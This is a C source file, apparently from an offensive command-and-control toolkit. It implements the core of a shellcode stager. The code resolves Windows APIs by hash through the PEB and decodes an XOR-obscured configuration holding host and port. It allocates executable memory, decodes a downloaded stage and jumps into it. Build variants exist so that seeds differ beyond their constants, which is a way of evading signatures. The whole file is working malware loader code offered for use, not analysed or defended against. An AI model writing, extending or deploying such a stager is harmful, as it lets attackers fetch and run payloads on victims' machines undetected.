/* stagers/core.c - the body every stager of ours is made of: the entry,
 * the configuration, the API lookup, the stage buffer and the hand-over to
 * the stage. The protocol (what fetches the stage) is the file included at
 * the end: stagers/build.py compiles this once per protocol and seed with
 * one STG_PROTO_* defined. The contract and the layouts are in stager.h.
 *
 * COFF self-containment - the same rules as udrl/ReflectiveLoader.c, and
 * stagers/build.py fails the build on a break of any of them:
 *   - NO string literals, NO static data: names are built on the stack from
 *     immediates, everything else is found by hash
 *   - NO CRT: __stosb / __movsb, never memset/memcpy-shaped loops, no 64-bit
 *     arithmetic on x86 (that is __allmul and friends), no switch (its jump
 *     table is absolute addresses in .text)
 *   - NO direct Win32 calls: every API is a pointer found at run time
 *   - only REL32 references inside the one code section
 *
 * The STG_S_* switches pick between equivalent shapes of the same code;
 * hashes.py sets them per seed (they exist so that two seeds do not differ
 * in their constants only), and no shape may change what the stager does. */

#include "stager.h"

STG_INLINE void stg_zero(void * d, unsigned long n) {
    __stosb((unsigned char *)d, 0, (STG_PTR)n);
}

/* ---- the hash (ASCII names, and UTF-16 module base names folded to lower
 * case) - stagers/hashes.py works it out the same way, step for step ---- */

STG_INLINE unsigned long stg_mix(unsigned long h, unsigned long c) {
#if STG_S_MIX == 0
    h = (h ^ c) * STG_H_MUL;
    return (h >> STG_H_ROT) | (h << (32 - STG_H_ROT));
#elif STG_S_MIX == 1
    h = (h >> STG_H_ROT) | (h << (32 - STG_H_ROT));
    return (h ^ c) * STG_H_MUL;
#elif STG_S_MIX == 2
    h ^= c;
    h += h << STG_H_ROT;
    return h ^ (h >> (32 - STG_H_ROT));
#else
    h = (h + c) * STG_H_MUL;
    return h ^ (h >> STG_H_ROT);
#endif
}

STG_INLINE unsigned long stg_hash_a(const char * s) {
    unsigned long h = STG_H_INIT;
    while (*s)
        h = stg_mix(h, (unsigned char)*s++);
    return h;
}

STG_INLINE unsigned long stg_hash_w(const unsigned short * s) {
    unsigned long h = STG_H_INIT;
    while (*s)
        h = stg_mix(h, (unsigned long)(*s++ | 0x20));
    return h;
}

/* ---- the API lookup: PEB -> Ldr -> InLoadOrderModuleList ---- */

STG_PTR stg_module(unsigned long want) {
    unsigned char * head = *(unsigned char **)(STG_PEB() + STG_PEB_LDR) + STG_LDR_INLOAD;
    unsigned char * cur = *(unsigned char **)head;
    while (cur != head) {
        void * base = *(void **)(cur + STG_LDR_DLLBASE);
        unsigned short * name = *(unsigned short **)(cur + STG_LDR_BASENAME);
        if (base != NULL && name != NULL && stg_hash_w(name) == want)
            return (STG_PTR)base;
        cur = *(unsigned char **)cur;
    }
    return 0;
}

void * stg_export(STG_PTR base, unsigned long want);

/* A forwarder is "DLL.Function" spelled inside the export directory
 * (kernel32's ExitThread is one: ntdll.RtlExitUserThread on Windows 10
 * 19044, measured with the hash probe). The same lookup in that DLL: its
 * name hashed the way a base name in the loader's list is - every
 * character folded with | 0x20, and ".dll" added when the forwarder
 * spells it without an extension - and it has to be loaded already. */
STG_NOINLINE void * stg_forward(const char * f) {
    unsigned long hm = STG_H_INIT, hf = STG_H_INIT, c;
    STG_PTR mod;
    while ((c = (unsigned char)*f++) != 0 && c != '.')
        hm = stg_mix(hm, c | 0x20);
    hm = stg_mix(stg_mix(stg_mix(stg_mix(hm, '.'), 'd'), 'l'), 'l');
    if (c == 0)
        return 0;
    while ((c = (unsigned char)*f++) != 0)
        hf = stg_mix(hf, c);
    mod = stg_module(hm);
    return mod ? stg_export(mod, hf) : 0;
}

/* The export whose name hashes to `want`. IMAGE_EXPORT_DIRECTORY (winnt.h;
 * _re/zigprobe/export_walk.py reads the same fields):
 *   +0x14 NumberOfFunctions, +0x18 NumberOfNames, +0x1C AddressOfFunctions,
 *   +0x20 AddressOfNames, +0x24 AddressOfNameOrdinals. An RVA that falls
 *   inside the export directory is not a function but a forwarder. */
void * stg_export(STG_PTR base, unsigned long want) {
    unsigned char * b = (unsigned char *)base;
    unsigned char * nth = b + *(unsigned long *)(b + 0x3C);
    unsigned long dir = *(unsigned long *)(nth + STG_EXPDIR);
    unsigned char * ed = b + dir;
    unsigned long lim = dir + *(unsigned long *)(nth + STG_EXPDIR + 4);
    unsigned long * names = (unsigned long *)(b + *(unsigned long *)(ed + 0x20));
    unsigned short * ords = (unsigned short *)(b + *(unsigned long *)(ed + 0x24));
    unsigned long * funcs = (unsigned long *)(b + *(unsigned long *)(ed + 0x1C));
    unsigned long n = *(unsigned long *)(ed + 0x18);
    unsigned long i, rva;
#if STG_S_WALK == 0
    for (i = 0; i < n; i++) {
#else
    for (i = n; i-- > 0; ) {
#endif
        if (stg_hash_a((const char *)(b + names[i])) != want)
            continue;
        rva = funcs[ords[i]];
        if (rva >= dir && rva < lim)
            return stg_forward((const char *)(b + rva));
        return b + rva;
    }
    return 0;
}

/* ---- the configuration: the head behind us, by its magics ---- */

STG_INLINE int stg_config(struct stg * s, STG_PTR pc) {
    unsigned long * q = (unsigned long *)((pc + 3) & ~(STG_PTR)3);
    unsigned long * top = (unsigned long *)(pc + STG_SCAN);
    unsigned long key, n, i, t, l;
    unsigned char * p, * e;
#if STG_S_SCAN == 0
    while (q + 2 <= top && (q[0] != STG_MAGIC0 || q[1] != STG_MAGIC1))
#else
    while (q + 2 <= top && (q[1] != STG_MAGIC1 || q[0] != STG_MAGIC0))
#endif
        q++;
    if (q + 2 > top)
        return 0;
    n = q[2] & 0xFFFF;
    key = q[3];
    p = (unsigned char *)(q + 4);
    e = p + n;
    for (i = 0; i < n; i++)
        p[i] = (unsigned char)(p[i] ^ (key >> ((i & 3) << 3)));
    while (p + 4 <= e) {
        t = *p++;
        p++;                                  /* reserved */
        l = p[0] | (p[1] << 8);
        p += 2;
        if (l > (unsigned long)(e - p))
            break;
        if (t - STG_T_PORT < 2)
            s->val[t - STG_T_PORT] = (unsigned short)(p[0] | (p[1] << 8));
        else if (t - STG_T_FLAGS < 4)
            s->num[t - STG_T_FLAGS] = *(unsigned long *)p;
        else if (t - STG_T_HOST < 5)
            s->str[t - STG_T_HOST] = (const char *)p;
        p += l;
    }
    return 1;
}

/* ---- the stage buffer ---- */

/* [0, fill + one chunk) may be written to. The whole buffer is reserved
 * when the first byte is needed and committed 64 KB at a time, so what is
 * RWX in the end is the stage and no more. A second commit of the same
 * range is nothing, so this is called before every read without counting. */
STG_INLINE int stg_commit(struct stg * s) {
    return s->VirtualAlloc(s->base, (s->fill + STG_CHUNK + STG_GRAN - 1) & ~(STG_GRAN - 1),
                           STG_MEM_COMMIT, STG_PAGE_RWX) != NULL;
}

/* The stage did not happen. The buffer goes, and the thread with it - the
 * launcher may have started us with nothing to return to. (stg_run is only
 * reached with VirtualFree and ExitThread in hand.) */
STG_NOINLINE void stg_fail(struct stg * s, unsigned long code) {
    if (s->base != NULL)
        s->VirtualFree(s->base, 0, STG_MEM_RELEASE);
    s->ExitThread(code);
}

/* ---- the hand-over: decode the stage and call its first byte ---- */

STG_NOINLINE void stg_go(struct stg * s, unsigned char * stage) {
    unsigned long key, len, c;
    unsigned char * d = stage + 8;

    if (s->stg_mode != STG_M_RAW) {
        /* [key][length ^ key][words]; the length is bytes of plain stage:
         * a whole number of words, and no more than what arrived */
        if (d > s->base + s->fill)
            stg_fail(s, STG_E_STAGE);
        key = *(unsigned long *)stage;
        len = *(unsigned long *)(stage + 4) ^ key;
        if ((len & 3) != 0 || d + len > s->base + s->fill)
            stg_fail(s, STG_E_STAGE);
#if STG_S_LOOP == 0
        {
            unsigned long i;
            for (i = 0; i < len; i += 4) {
                c = *(unsigned long *)(d + i);
                c ^= key;
                key ^= c;
                *(unsigned long *)(d + i) = c;
            }
        }
#else
        {
            unsigned char * e = d + len;
            do {
                c = *(unsigned long *)d;
                c ^= key;
                key ^= c;
                *(unsigned long *)d = c;
                d += 4;
            } while (d < e);
            d -= len;
        }
#endif
        /* the stage is what the words became; raw, it is what was received -
         * the call below is to `stage`, never to d: a first version called
         * d in both modes, which in raw mode is eight bytes into the stage,
         * in the middle of its first instruction (the self-test's raw case) */
        stage = d;
    }
    /* a beacon never comes back from here; when something does (the
     * self-test's stage sums its own bytes and returns), the low byte of
     * what it returned rides along in the thread's exit code */
    c = ((STG_STAGE)stage)(0);
    stg_fail(s, STG_E_RETURN + (c & 0xFF));
}

/* ---- the entry: byte 0 of the blob is a short prologue build.py puts in
 * front (x64: the return address off, and rsp,-16, it back on: the
 * launcher's stack alignment is not ours to choose; x86: nothing but the
 * call), it calls this, and what follows the call is the way back to the
 * launcher for the cases that end with a number instead of the stage ---- */

unsigned long stg_run(struct stg * s);      /* the protocol file, below */

/* __cdecl: the prologue's call pushed a return address and no argument, so
 * the argument this reads is whatever the launcher had in front of it
 * (x86: the thread's own return address) - it is compared with the
 * re-entry magic and with nothing else. A __stdcall return would pop four
 * bytes of it that are not ours. */
__declspec(noinline) unsigned long __cdecl stg_entry(void * arg) {
    struct stg s;
    /* volatile: our address is a run-time number. Written as the plain
     * symbol it is, the compiler folds stg_config's bound (pc + STG_SCAN)
     * and anything else added to it into references with constant addends
     * (lea [rip + stg_entry + 0x810]) - which the extraction cannot fix (it
     * writes symbol - (site + 4) over the field, as the team server does),
     * and one compiler dropped the bound altogether. */
    volatile STG_PTR pc = 0;
#if defined(_M_IX86)
    /* x86: our own address without an absolute reference. A real call to
     * ourselves puts an address inside this function on the stack, and the
     * re-entered call reads it (the return address). The volatile store and
     * load after the call keep the compiler from turning the recursion into
     * a tail jump, which would hand back the OUTER return address. Nothing
     * is passed in on either entry, so the magic only tells the two apart. */
    if ((STG_PTR)arg != STG_REENTRY) {
        volatile STG_PTR keep = 0;
        unsigned long r = stg_entry((void *)STG_REENTRY);
        keep = (STG_PTR)&keep;
        return r + (keep & 0);
    }
#endif
    stg_zero(&s, sizeof(s));
    STG_OWN(pc);
    if (!stg_config(&s, pc))
        return STG_E_CONFIG;
    s.kern = stg_module(STG_H_KERNEL32);
    if (s.kern == 0)
        return STG_E_KERNEL32;
#if STG_S_WALK == 0
    s.VirtualAlloc = (STG_VALLOC)stg_export(s.kern, STG_H_VirtualAlloc);
    s.VirtualFree = (STG_VFREE)stg_export(s.kern, STG_H_VirtualFree);
    s.ExitThread = (STG_EXIT)stg_export(s.kern, STG_H_ExitThread);
    s.LoadLibraryA = (STG_LOADLIBA)stg_export(s.kern, STG_H_LoadLibraryA);
#else
    s.LoadLibraryA = (STG_LOADLIBA)stg_export(s.kern, STG_H_LoadLibraryA);
    s.ExitThread = (STG_EXIT)stg_export(s.kern, STG_H_ExitThread);
    s.VirtualFree = (STG_VFREE)stg_export(s.kern, STG_H_VirtualFree);
    s.VirtualAlloc = (STG_VALLOC)stg_export(s.kern, STG_H_VirtualAlloc);
#endif
    /* the number says which one was not found (1 VirtualAlloc, 2 VirtualFree,
     * 3 ExitThread, 4 LoadLibraryA) */
    if (s.VirtualAlloc == NULL)
        return STG_E_K32API + 1;
    if (s.VirtualFree == NULL)
        return STG_E_K32API + 2;
    if (s.ExitThread == NULL)
        return STG_E_K32API + 3;
    if (s.LoadLibraryA == NULL)
        return STG_E_K32API + 4;
    return stg_run(&s);
}

/* ---- the protocol ---- */

#if defined(STG_PROTO_HTTP)
#include "http.c"
#elif defined(STG_PROTO_HTTPS)
#define STG_SSL 1
#include "http.c"
#else
#error "no protocol: build.py defines one STG_PROTO_*"
#endif
